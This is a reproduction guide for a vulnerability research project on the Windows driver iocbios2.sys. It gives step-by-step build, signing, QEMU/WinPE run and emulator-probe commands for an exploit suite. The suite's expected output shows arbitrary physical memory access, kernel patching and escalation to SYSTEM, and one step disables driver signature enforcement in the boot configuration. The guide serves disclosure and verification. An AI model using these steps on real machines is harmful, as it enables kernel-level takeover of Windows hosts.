# Reproduction Guide

Everything in this repository can be checked without a Windows host. This guide
covers the one-command paths first, then the manual procedures and optional
rebuilds.

Run all commands from the repository root unless stated otherwise.

The repo clone does not include third-party binaries. For the live run and the
emulator proofs, download the six files listed in
[`../third_party/README.md`](../third_party/README.md) from
[MEGA](https://mega.nz/folder/O9cjAT4T#PTW_jV0JRKsA9ISEy4RB_Q) or the
[transfer.it mirror](https://transfer.it/t/b7lafhExWShT), and place them in
`third_party/` without renaming. The local working copy may already contain
them.

---

## 1. Requirements

| Task | Requirements |
|---|---|
| One-command WinPE run | Python 3.8+, `qemu-system-x86_64` (tested with QEMU 11.1.2), ~2 GB free RAM, ~40 MB scratch disk |
| Emulator proofs | Python 3.8+, `unicorn==2.1.4`, `pefile` (install from `exploit/emulator/requirements.txt`) |
| Build Windows binaries | `x86_64-w64-mingw32-gcc` with mingw-w64 DDK headers, `osslsigncode` (for signing helpers) |
| Verify evidence | Python 3, standard Unix `shasum` or `sha256sum`, `tar`-free text tools |
| Rebuild WinPE ISO (optional) | `wimlib-imagex`, `xorrisofs` |
| Manual FAT image editing | bundled `scripts/fatutil.py` (no `hdiutil` required) |

Host-tested platform: macOS arm64 with Homebrew tools. Linux should work with
the same tools. QEMU runs TCG, so no KVM/HVF is required.

---

## 2. One-Command Live WinPE/QEMU Run

```sh
./scripts/run_winpe.sh
```

What it does:

1. Copies `third_party/iocdata_base.raw` to `.work/winpe-run/run.raw`.
2. Injects:
   - `exploit/prebuilt/ioc_weaponize.exe` as `IOCEXP.EXE`
   - `exploit/prebuilt/porthelper_fixed.sys` as `PORTHELP.SYS`
   using the bundled FAT16 helper (`scripts/fatutil.py`).
3. Boots QEMU with:
   - `-machine pc` (i440fx), 2 vCPUs, 2 GB RAM, `-cpu max`, TCG
   - `third_party/winpe_exp_crlf.iso`
   - raw IDE data disk
   - `-display none -monitor none -no-reboot -net none`
   - optional `-debugcon` log
4. Extracts `HAVOC.TXT` from the FAT disk into `.work/winpe-run/HAVOC.TXT`.
5. Prints the log and exits 0 only if `=== RESULT: failures=0 ===` appears.

Expected duration: roughly 3–6 minutes per attempt under TCG. Timeout defaults
to 900 seconds per attempt and the runner retries up to three times with a fresh
disk copy, because the `PhysHelper` child lookup occasionally fails on this
image. Override with `TIMEOUT=1200` or `RETRIES=5`.

### Options

```sh
# Use a rebuilt exploit binary instead of the canonical prebuilt one
IOC_EXE=build/ioc_weaponize.exe ./scripts/run_winpe.sh

# Override timeout, attempts, or QEMU binary
TIMEOUT=1200 RETRIES=5 QEMU=/path/to/qemu-system-x86_64 ./scripts/run_winpe.sh

# Keep results in a custom directory
WORK_DIR=/tmp/ioc-run ./scripts/run_winpe.sh
```

The runner uses `exploit/prebuilt/porthelper_fixed.sys` as `PORTHELP.SYS`
unless `PORTHELPER_SYS` is set. The ISO's startup script loads `iocbios2`,
`PhysHelper`, and (if present) `PortHelper`, then runs `X:\ioc\ioc_exp.exe`
with stdout redirected to `HAVOC.TXT`.

### Expected output

The tail should contain:

```text
  [PASS] 0x2488 single-byte OUT to CMOS
  [PASS] 0x2444 unrestricted RDMSR oracle (LSTAR/CSTAR/GS/KGS)
  [PASS] 0x2450/0x2454 arbitrary physical R/W via MCHBAR rebase
  [PASS] kernel text physical read/write: gate patch + restore
  [PASS] data-only token escalation via MCHBAR + 0x2450/0x2454
  [PASS] 0x2018 pool-slack leak probe executed
  [PASS] PreviousMode(+0x232)=0 live gate bypass

Final MCHBAR restore: 0x0000000000000000

=== RESULT: failures=0 ===
```

The canonical captured output is
[`evidence/live-winpe/final-weaponized/HAVOC.TXT`](../evidence/live-winpe/final-weaponized/HAVOC.TXT).

---

## 3. Manual WinPE/QEMU Procedure

### 3.1 Inject files into the FAT16 data disk

The data image is a 32 MB FAT16 image starting at sector 0 (also compatible
with a partition table). `scripts/fatutil.py` reads/writes 8.3 names in the
root directory.

```sh
mkdir -p .work/manual
cp third_party/iocdata_base.raw .work/manual/run.raw
python3 - <<'PY'
import sys
sys.path.insert(0, "scripts")
from fatutil import Fat16

f = Fat16(".work/manual/run.raw", writable=True)
f.add_file("IOCEXP.EXE", open("exploit/prebuilt/ioc_weaponize.exe", "rb").read())
f.add_file("PORTHELP.SYS", open("exploit/prebuilt/porthelper_fixed.sys", "rb").read())
print([(e[1], e[3]) for e in f.entries()])
f.close()
PY
```

The base image already contains `IOCDATA.TAG`, the marker used by `startnet.cmd`.

### 3.2 Run QEMU (i440fx)

```sh
qemu-system-x86_64 \
  -accel tcg,thread=multi -smp 2 -m 2048 -cpu max -machine pc \
  -drive file=.work/manual/run.raw,format=raw,if=ide,index=0 \
  -cdrom third_party/winpe_exp_crlf.iso -boot d \
  -display none -monitor none -no-reboot -net none \
  -debugcon file:.work/manual/debugcon.log
```

QEMU exits when the guest calls `wpeutil shutdown`; the exit code is 0.
`-debugcon` receives one character per progress marker (e.g. `BBCCSS...`).

### 3.3 Extract and read the result log

```sh
python3 - <<'PY'
import sys
sys.path.insert(0, "scripts")
from fatutil import Fat16

f = Fat16(".work/manual/run.raw")
data = f.read_file("HAVOC.TXT")
assert data is not None, "HAVOC.TXT missing"
open(".work/manual/HAVOC.TXT", "wb").write(data)
print(data.decode("utf-8", "replace"))
f.close()
PY
```

### 3.4 Run on q35 (ECAM)

To exercise the q35/ECAM path (e.g. for PCI/ECAM/SMM experiments), replace
`-machine pc` with:

```sh
-machine q35,smm=on
```

The `winpe_exp_crlf.iso` startup logic is machine-independent. Some helper
behavior differs: on q35, ECAM is at `0xB0000000` and the host bridge MCHBAR can
be rebased by writing `ECAM + 0x48` through `0x248C+0x201C`. The firmware/SMM
exploit ISO used in the original research is not bundled; to rebuild it or to
reproduce its log, see [§7](#7-optional-rebuild-the-winpe-iso) and
`evidence/live-winpe/firmware-smm/qemu_havoc.txt`.

---

## 4. Emulator Proofs

### 4.1 Install

Using a virtual environment:

```sh
python3 -m venv .venv
. .venv/bin/activate
python -m pip install -r exploit/emulator/requirements.txt
```

`exploit/emulator/requirements.txt` pins `unicorn==2.1.4` and `pefile`.

### 4.2 Run all probes

```sh
./scripts/test_emulator.sh
```

The script selects a Python interpreter that can import `unicorn` and `pefile`.
If none is found, it creates `.venv/` and installs the requirements. To pick a
specific interpreter:

```sh
PYTHON=/path/to/python ./scripts/test_emulator.sh
```

It runs these probes against `third_party/iocbios2.sys`:

| Probe | Demonstrates |
|---|---|
| `version` | `0x2004` returns `0x06050104` |
| `filter` | dead SEH filters: `0xC0000005` → 0, code `1` → 1 |
| `race` | `Unknown1B8` flip → `MmUnmapIoSpace` on contiguous allocation |
| `leak_cpuid` | driver-level uninitialized tail in `0x2448` under `0xCC` prefill |
| `leak_portread` | `0x2484` stale tail under prefill |
| `leak_portwrite` | `0x2488` stale tail under prefill |
| `notify_leak` | `0x245C` InLen=7 leaves `0xCC` byte; Info=8 |
| `phys_read_oob` | `0x2018` 6-byte over-read exposes `0x99` guard bytes |
| `hpet_overflow` | `0x2460` overflows 8-byte SystemBuffer with 0x400 bytes |
| `cached_overflow` | `0x248C` + `0x201C` writes past `0xC00` mapping |
| `hpet_write` | `0x2464` maps and writes a HPET-stage buffer |
| `alloc_fail` | `0x2464` second allocation failure returns `0xE` and leaks |
| `msr_bypass` | `0x2444` reads disallowed MSRs, status still success |
| `oc_bypass` | `0x2424` accepts MSR `0x150` bypassing OC filter |
| `msr_leak_fail` | `0x2420` faulting RDMSR returns bytes from stack slot |
| `pci` | `0x244C`/`0x2458`/`0x2450`/`0x2454` PCI/physical paths |
| `last_echo` | `0x242C` reads transfer-buffer PA echo |

### 4.3 Run one probe

```sh
python3 exploit/emulator/ioc_emu.py filter
python3 exploit/emulator/ioc_emu.py hpet_overflow
python3 exploit/emulator/ioc_emu.py phys_read_oob
python3 exploit/emulator/ioc_emu.py msr_bypass
python3 exploit/emulator/ioc_emu.py cached_overflow
python3 exploit/emulator/ioc_emu.py race
```

`IOC_DRIVER=/path/to/iocbios2.sys` overrides the driver path (default:
`third_party/iocbios2.sys` relative to the repository root). Use `--trace` for
instruction tracing.

### 4.4 Expected results

Baseline expected outputs are preserved in
[`evidence/emulator/baseline_emulator_proof.txt`](../evidence/emulator/baseline_emulator_proof.txt)
and the enhanced research proofs under `evidence/emulator/`. The key values:

- `filter`: `0xC0000005 -> 0`, `0x1 -> 1` at three filter addresses.
- `race`: final line `cleanup used MmUnmapIoSpace on contiguous allocation: True`.
- `notify_leak`: `info: 0x8`, output ending in `cc`.
- `msr_bypass`: output `bitmask@0x10: 0x1`, `slot0 ... value` non-zero.
- `hpet_overflow`: `alloc=8`, guard bytes changed after offset 8.
- `alloc_fail`: logs show second allocation failure and no free.

The emulator uses `0xCC` prefill deliberately. Its tails are driver-level
non-initialization proofs, not predictions of the live 19041.1 tail bytes (see
V-21 in [VULNERABILITIES.md](VULNERABILITIES.md)).

---

## 5. Build From Source

```sh
./scripts/build.sh
```

The script:

1. Locates `x86_64-w64-mingw32-gcc` and computes its sysroot.
2. Sets `DDK="$SYSROOT/x86_64-w64-mingw32/include/ddk"` unless `DDK` is
   provided.
3. Builds user-mode exploit binaries with `-O2 -static`.
4. Builds helper drivers with `-O2 -nostdlib -ffreestanding -mno-red-zone
   -fno-stack-protector -Wl,--subsystem,native -Wl,--entry,DriverEntry`.
5. Signs helpers with `osslsigncode` using `artifacts/testcert.pem` and
   `artifacts/testkey.pem` when available.

| Output in `build/` | Source | Build flags |
|---|---|---|
| `ioc_weaponize.exe` | `exploit/windows/ioc_weaponize.c` | `-O2 -static -ladvapi32` |
| `ioc_poc.exe` | `exploit/windows/ioc_poc.c` | `-O2 -static -ladvapi32` |
| `loaddrv.exe` | `exploit/windows/loaddrv.c` | `-O2 -static -ladvapi32 -lcrypt32` |
| `physhelper_unsigned.sys` / `physhelper_signed.sys` | `exploit/windows/physhelper.c` | kernel flags + `-lntoskrnl -lhal -lgcc -lkernel32` |
| `porthelper_unsigned.sys` / `porthelper_signed.sys` | `exploit/windows/porthelper.c` | same |
| `startnet.cmd` | `exploit/windows/startnet.cmd` | copied for reference |

Manual equivalents:

```sh
# User-mode
x86_64-w64-mingw32-gcc -O2 -static -o build/ioc_weaponize.exe \
  exploit/windows/ioc_weaponize.c -ladvapi32
x86_64-w64-mingw32-gcc -O2 -static -o build/ioc_poc.exe \
  exploit/windows/ioc_poc.c -ladvapi32
x86_64-w64-mingw32-gcc -O2 -static -o build/loaddrv.exe \
  exploit/windows/loaddrv.c -ladvapi32 -lcrypt32

# DDK headers; adjust to your toolchain
SYSROOT="$(x86_64-w64-mingw32-gcc -print-sysroot)"
DDK="$SYSROOT/x86_64-w64-mingw32/include/ddk"
CFLAGS="-O2 -nostdlib -ffreestanding -mno-red-zone -fno-stack-protector -I$DDK"
LDFLAGS="-Wl,--subsystem,native -Wl,--entry,DriverEntry -lntoskrnl -lhal -lgcc -lkernel32"

x86_64-w64-mingw32-gcc $CFLAGS $LDFLAGS -o build/physhelper_unsigned.sys exploit/windows/physhelper.c
x86_64-w64-mingw32-gcc $CFLAGS $LDFLAGS -o build/porthelper_unsigned.sys exploit/windows/porthelper.c

osslsigncode sign -certs artifacts/testcert.pem -key artifacts/testkey.pem \
  -n "IOC Test Signer" -h sha256 \
  -in build/physhelper_unsigned.sys -out build/physhelper_signed.sys
osslsigncode sign -certs artifacts/testcert.pem -key artifacts/testkey.pem \
  -n "IOC Test Signer" -h sha256 \
  -in build/porthelper_unsigned.sys -out build/porthelper_signed.sys
```

The canonical prebuilt binaries are in `exploit/prebuilt/` with hashes in
`exploit/prebuilt/SHA256SUMS`. Rebuilt binaries can differ in PE timestamp or
metadata even when source and compiler are the same; the C source is the
canonical implementation.

### Running a rebuilt exploit

```sh
IOC_EXE=build/ioc_weaponize.exe ./scripts/run_winpe.sh
```

To use a rebuilt PortHelper too:

```sh
IOC_EXE=build/ioc_weaponize.exe \
PORTHELPER_SYS=build/porthelper_signed.sys \
./scripts/run_winpe.sh
```

---

## 6. Verify Evidence Offline

```sh
./scripts/verify_evidence.sh
```

Checks:

- SHA-256 of target files, prebuilt binaries, ISO, FAT base image.
- Canonical evidence assertions in the main live log:
  - `=== RESULT: failures=0 ===`
  - `child-token-user=S-1-5-18`
  - `[PASS] PreviousMode(+0x232)=0 live gate bypass`
  - `Final MCHBAR restore: 0x0000000000000000`
- Presence of BSOD stop-code text, firmware SMM marker PASS, q35 ECAM
  identifiers, and baseline chain tokens.

Exit code is 0 only when every check passes.

---

## 7. Optional: Rebuild the WinPE ISO

The `third_party/winpe_exp_crlf.iso` image is ready to run. To rebuild it from a
Windows 10 19041.1 WinPE staging tree (e.g. extracted from an ADK WinPE or the
original `winpe_x64_havoc.iso`):

1. Extract or obtain an ISO tree containing `Boot/BCD`, `EFI/`, `bootmgr`,
   `bootmgr.efi`, `sources/boot.wim`, `bios_boot.img`, `efi_boot.img`.
2. Update the WIM with `startnet.cmd` and the `/ioc/` payloads:

   ```sh
   wimlib-imagex update boot.wim 1 <<'EOF'
   add exploit/windows/startnet.cmd /Windows/System32/startnet.cmd
   add exploit/prebuilt/loaddrv.exe /ioc/loaddrv.exe
   add exploit/prebuilt/physhelper_signed.sys /ioc/physhelper.sys
   add artifacts/testcert.cer /ioc/testcert.cer
   add exploit/prebuilt/ioc_poc.exe /ioc/ioc_poc.exe
   add third_party/iocbios2.sys /ioc/iocbios2.sys
   EOF
   ```

   The bundled ISO's `startnet.cmd` is the version copied from
   `research/agents/20-dynamic-qemu-runner`; it loads `PhysHelper` and optional
   `PORTHELP.SYS`, runs `IOCEXP.EXE` from the FAT disk if present, else runs
   `X:\ioc\ioc_poc.exe havoc`.

3. Ensure the BCD has test signing and integrity checks disabled. The original
   modified BCD was `boot/winpe_x64_bcd_testsigning.bin` in the source package;
   it is not bundled here. On an existing test-signed ISO, confirm with
   `bcdedit /store Boot/BCD /enum all` inside Windows or `wimlib-imagex` tools
   as applicable; the relevant settings are:

   ```text
   testsigning        Yes
   nointegritychecks  Yes
   ```

4. Rebuild the ISO:

   ```sh
   xorrisofs -iso-level 3 -J -joliet-long -d -N -V CD_ROM \
     -b bios_boot.img -no-emul-boot -boot-load-size 8 \
     -eltorito-alt-boot -e efi_boot.img -no-emul-boot \
     -o build/winpe_exp_crlf.iso iso_tree
   ```

5. Update `third_party/winpe_exp_crlf.iso` (or pass a custom path via
   `WINPE_ISO=... ./scripts/run_winpe.sh`).

The original modified BCD hash and WIM hash are recorded in
[docs/PROVENANCE.md](PROVENANCE.md).

---

## 8. Troubleshooting

| Symptom | Cause / fix |
|---|---|
| `run_winpe.sh` times out | TCG boot can take 3–6 minutes; raise `TIMEOUT=1200`. Under heavy parallel load it can take longer. |
| QEMU not found | Install QEMU or set `QEMU=/path/to/qemu-system-x86_64`. |
| `HAVOC.TXT` missing | The guest never reached the IOCDATA disk. Check ISO boot and `.work/winpe-run/qemu.log`; verify `IOCDATA.TAG` exists on the base image. |
| Test fails at `0x2454`/`0x2450` | `MmMapIoSpace` may fail error 31 on a window containing active page-table pages. Rerun; the suite has a 32-bit fallback for short writes. Boot-time KASLR/layout causes different windows. |
| `CreateFile(\\.\iocbios2) failed err=2` | Expected before the service is created. The suite creates/starts it; `startnet.cmd` copies the driver. |
| Child does not report SYSTEM | Check the suite log for `MATCH` lines and child exit code; `PhysHelper FINDPROC` names must match `ioc_exp.exe` (the ISO copies `IOCEXP.EXE` to `X:\ioc\ioc_exp.exe`). |
| `filter` or emulator tests fail to import | `unicorn`/`pefile` missing; install `exploit/emulator/requirements.txt` or let `test_emulator.sh` create `.venv/`. |
| Build cannot find `ntddk.h` | Pass `DDK=/path/to/mingw/include/ddk` or install mingw-w64 DDK headers. |
| `osslsigncode` missing | Helpers build unsigned; signing is skipped. Running them in the guest requires test-signing trust, which the bundled signed helpers already have. |
| QEMU process left running | Run `pkill -f qemu-system-x86_64` or inspect `.work/winpe-run/`. |

---

## 9. Reproducing Research That Is Not Automated Here

The full research reports contain commands for their own probes (MSR tests,
firmware ISO, race tests, variant diff, etc.). Some used custom ISOs or helper
builds that are not bundled individually. Their preserved reports are under
`research/agents/*/findings.md`, and the canonical proof logs are under
`evidence/`. Where a report command refers to `weaponization/<agent>/...`, the
equivalent current location is `research/agents/NN-<slug>/` (report only) and
`evidence/` (curated logs). The canonical prebuilt suite and emulator cover the
core reproducible path.
